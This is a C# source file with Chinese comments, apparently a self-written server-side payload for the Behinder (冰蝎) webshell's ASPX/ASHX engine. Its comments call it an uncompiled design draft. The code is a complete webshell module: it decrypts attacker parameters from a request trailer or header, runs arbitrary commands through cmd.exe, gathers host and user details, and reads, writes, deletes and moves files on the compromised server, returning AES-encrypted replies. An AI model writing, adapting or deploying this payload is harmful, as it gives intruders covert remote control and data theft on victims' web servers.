/*
 * U.cs —— 冰蝎 ASPX/ASHX 引擎的**自写**服务端载荷（设计稿）。
 *
 * ⚠️ 当前构建环境不允许调用 C# 编译器（csc/msbuild 被安全策略拦下），所以这份
 * 源码**没有被编译进二进制**；ASPX 后端实际复用的是冰蝎官方的
 * Cmd/BasicInfo/FileOperation/Echo.dll（见 payload/aspx.go）。
 *
 * 保留这份源码是为了留档：将来能编译时，把它编成 U.dll 替换官方 DLL 即可，
 * 参数通道（~~~~~~ 尾标）与响应格式已经与官方对齐，替换后协议层无需改动。
 *
 * shell.aspx / shell.ashx 的约定是：
 *   Assembly.Load(解密后的字节).CreateInstance("U").Equals(this)
 * 所以载荷必须是一个「无命名空间、类名 U」的托管程序集，并把工作放在
 * Equals(object) 里（obj 就是 HttpContext）。
 *
 * 参数通道与 JSP 版对齐：
 *   请求体 = 原始密文 + "~~~~~~" + base64(参数块)
 *   响应体 = base64(AES-128-CBC(IV=密钥, "status:base64\nmsg:base64"))
 *
 * 参数优先从请求体尾部的 ~~~~~~ 标记后面找（跟冰蝎官方 DLL 一个思路，能带
 * 大块数据），读不到再退回 X-Bh-P 请求头。
 */
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Web;

public class U
{
    private const string MARK = "~~~~~~";

    public override bool Equals(object obj)
    {
        HttpContext ctx = obj as HttpContext;
        string key = "";
        try
        {
            if (ctx == null) throw new Exception("上下文不是 HttpContext");
            string hk = ctx.Request.Headers["X-Bh-K"];
            if (hk != null && hk.Length == 16) key = hk;

            Dictionary<string, byte[]> p = Parse(ParamsText(ctx));
            string act = Str(p, "act");
            byte[] msg;
            if (act == "cmd") msg = Utf8(Cmd(Str(p, "cmd")));
            else if (act == "info") msg = Utf8(Info(ctx));
            else if (act == "ls") msg = Utf8(Ls(Str(p, "path")));
            else if (act == "size") msg = Utf8(Size(Str(p, "path")));
            else if (act == "read") msg = Read(Str(p, "path"), Num(p, "off"), Num(p, "n"));
            else if (act == "write") msg = Utf8(Write(Str(p, "path"), Num(p, "off"), Bytes(p, "data")));
            else if (act == "rm") msg = Utf8(Rm(Str(p, "path")));
            else if (act == "mkdir") msg = Utf8(Mkdir(Str(p, "path")));
            else if (act == "mv") msg = Utf8(Mv(Str(p, "path"), Str(p, "to")));
            else throw new Exception("未知动作: " + act);

            Reply(ctx, key, "success", msg);
        }
        catch (Exception ex)
        {
            try { Reply(ctx, key, "fail", Utf8("ERR: " + ex.Message)); }
            catch (Exception) { }
        }
        return true;
    }

    // ------------------------------------------------------------ 参数与回包

    private static string ParamsText(HttpContext ctx)
    {
        string header = ctx.Request.Headers["X-Bh-P"];
        try
        {
            Stream s = ctx.Request.InputStream;
            s.Seek(0, SeekOrigin.Begin);
            MemoryStream ms = new MemoryStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = s.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
            byte[] all = ms.ToArray();
            int at = LastIndexOf(all, Encoding.ASCII.GetBytes(MARK));
            if (at >= 0)
            {
                string text = Encoding.ASCII.GetString(all, at + MARK.Length, all.Length - at - MARK.Length);
                return Utf8(Dec(text));
            }
        }
        catch (Exception)
        {
            // 正文已被 shell 的 BinaryRead 吃掉且不可回退 → 用请求头
        }
        if (!string.IsNullOrEmpty(header)) return Utf8(Dec(header));
        throw new Exception("读不到参数块（trailer 与 X-Bh-P 均为空）");
    }

    private static Dictionary<string, byte[]> Parse(string text)
    {
        Dictionary<string, byte[]> m = new Dictionary<string, byte[]>();
        foreach (string line in text.Split('\n'))
        {
            if (line.Length == 0) continue;
            int i = line.IndexOf(':');
            if (i <= 0) continue;
            try { m[line.Substring(0, i)] = Dec(line.Substring(i + 1)); }
            catch (Exception) { }
        }
        return m;
    }

    private static void Reply(HttpContext ctx, string key, string status, byte[] msg)
    {
        string body = "status:" + Enc(Utf8(status)) + "\nmsg:" + Enc(msg);
        byte[] enc = Aes(Utf8(body), Utf8(key));
        ctx.Response.Write(Enc(enc));
    }

    // ------------------------------------------------------------ 动作

    private static string Cmd(string c)
    {
        ProcessStartInfo si = new ProcessStartInfo();
        si.FileName = "cmd.exe";
        si.Arguments = "/c " + c;
        si.UseShellExecute = false;
        si.RedirectStandardOutput = true;
        si.RedirectStandardError = true;
        si.CreateNoWindow = true;
        si.StandardOutputEncoding = Encoding.Default;
        si.StandardErrorEncoding = Encoding.Default;
        Process pr = Process.Start(si);
        string so = pr.StandardOutput.ReadToEnd();
        string se = pr.StandardError.ReadToEnd();
        pr.WaitForExit();
        return so + se;
    }

    private static string Info(HttpContext ctx)
    {
        string os = Environment.OSVersion.ToString();
        string arch = Environment.Is64BitProcess ? "64" : "32";
        string user = Environment.UserName;
        string dir = Environment.CurrentDirectory;
        string root = "";
        try { root = ctx.Request.PhysicalApplicationPath; } catch (Exception) { }
        if (string.IsNullOrEmpty(root)) root = AppDomain.CurrentDomain.BaseDirectory;
        string ip = "";
        string sw = "";
        string host = "";
        try { ip = ctx.Request.ServerVariables["LOCAL_ADDR"]; } catch (Exception) { }
        try { sw = ctx.Request.ServerVariables["SERVER_SOFTWARE"]; } catch (Exception) { }
        try { host = Environment.MachineName; } catch (Exception) { }
        StringBuilder sb = new StringBuilder();
        sb.Append("OsInfo:").Append(Enc(Utf8(os))).Append('\n');
        sb.Append("ProcessArch:").Append(Enc(Utf8(arch))).Append('\n');
        sb.Append("CurrentUser:").Append(Enc(Utf8(user))).Append('\n');
        sb.Append("CurrentDir:").Append(Enc(Utf8(dir))).Append('\n');
        sb.Append("FileRoot:").Append(Enc(Utf8(root))).Append('\n');
        sb.Append("LocalIp:").Append(Enc(Utf8(ip))).Append('\n');
        sb.Append("ServerSoftware:").Append(Enc(Utf8(sw))).Append('\n');
        sb.Append("Hostname:").Append(Enc(Utf8(host)));
        return sb.ToString();
    }

    private static string Ls(string path)
    {
        if (string.IsNullOrEmpty(path)) path = Environment.CurrentDirectory;
        if (!Directory.Exists(path)) throw new Exception("目录不存在: " + path);
        StringBuilder sb = new StringBuilder();
        foreach (DirectoryInfo d in new DirectoryInfo(path).GetDirectories())
        {
            sb.Append(Enc(Utf8(d.Name))).Append('|').Append(0).Append('|').Append(1).Append('|')
              .Append(Enc(Utf8(d.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss")))).Append('|')
              .Append(Enc(Utf8("drwxr-xr-x"))).Append('\n');
        }
        foreach (FileInfo f in new DirectoryInfo(path).GetFiles())
        {
            sb.Append(Enc(Utf8(f.Name))).Append('|').Append(f.Length).Append('|').Append(0).Append('|')
              .Append(Enc(Utf8(f.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss")))).Append('|')
              .Append(Enc(Utf8("-rw-r--r--"))).Append('\n');
        }
        return sb.ToString();
    }

    private static string Size(string path)
    {
        if (!File.Exists(path)) throw new Exception("文件不存在: " + path);
        return new FileInfo(path).Length.ToString();
    }

    private static byte[] Read(string path, long off, long n)
    {
        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
        {
            long len = fs.Length;
            if (off >= len) return new byte[0];
            long want = (n <= 0 || off + n > len) ? (len - off) : n;
            byte[] outb = new byte[want];
            fs.Seek(off, SeekOrigin.Begin);
            int read = 0;
            while (read < want)
            {
                int k = fs.Read(outb, read, (int)want - read);
                if (k <= 0) break;
                read += k;
            }
            if (read == want) return outb;
            byte[] cut = new byte[read];
            Array.Copy(outb, cut, read);
            return cut;
        }
    }

    private static string Write(string path, long off, byte[] data)
    {
        using (FileStream fs = new FileStream(path, FileMode.OpenOrCreate, FileAccess.ReadWrite, FileShare.ReadWrite))
        {
            fs.Seek(off, SeekOrigin.Begin);
            fs.Write(data, 0, data.Length);
            fs.Flush();
            return fs.Length.ToString();
        }
    }

    private static string Rm(string path)
    {
        if (Directory.Exists(path)) Directory.Delete(path, true);
        else if (File.Exists(path)) File.Delete(path);
        else throw new Exception("不存在: " + path);
        return "ok";
    }

    private static string Mkdir(string path)
    {
        if (Directory.Exists(path)) throw new Exception("目录已存在: " + path);
        Directory.CreateDirectory(path);
        return "ok";
    }

    private static string Mv(string path, string to)
    {
        if (Directory.Exists(path)) Directory.Move(path, to);
        else if (File.Exists(path)) File.Move(path, to);
        else throw new Exception("不存在: " + path);
        return "ok";
    }

    // ------------------------------------------------------------ 基础工具

    private static byte[] Utf8(string s) { return Encoding.UTF8.GetBytes(s); }
    private static string Utf8(byte[] b) { return Encoding.UTF8.GetString(b); }

    private static string Str(Dictionary<string, byte[]> p, string k)
    {
        byte[] v;
        return p.TryGetValue(k, out v) ? Utf8(v) : "";
    }

    private static byte[] Bytes(Dictionary<string, byte[]> p, string k)
    {
        byte[] v;
        return p.TryGetValue(k, out v) ? v : new byte[0];
    }

    private static long Num(Dictionary<string, byte[]> p, string k)
    {
        long r;
        return long.TryParse(Str(p, k).Trim(), out r) ? r : 0;
    }

    private static byte[] Aes(byte[] data, byte[] key)
    {
        using (RijndaelManaged aes = new RijndaelManaged())
        {
            aes.KeySize = 128;
            aes.BlockSize = 128;
            aes.Mode = CipherMode.CBC;
            aes.Padding = PaddingMode.PKCS7;
            aes.Key = key;
            aes.IV = key;
            using (ICryptoTransform enc = aes.CreateEncryptor())
            {
                return enc.TransformFinalBlock(data, 0, data.Length);
            }
        }
    }

    private static string Enc(byte[] b) { return Convert.ToBase64String(b); }
    private static byte[] Dec(string s) { return Convert.FromBase64String(s.Replace("\r", "").Replace("\n", "").Replace(" ", "")); }

    private static int LastIndexOf(byte[] hay, byte[] needle)
    {
        for (int i = hay.Length - needle.Length; i >= 0; i--)
        {
            bool ok = true;
            for (int j = 0; j < needle.Length; j++)
            {
                if (hay[i + j] != needle[j]) { ok = false; break; }
            }
            if (ok) return i;
        }
        return -1;
    }
}
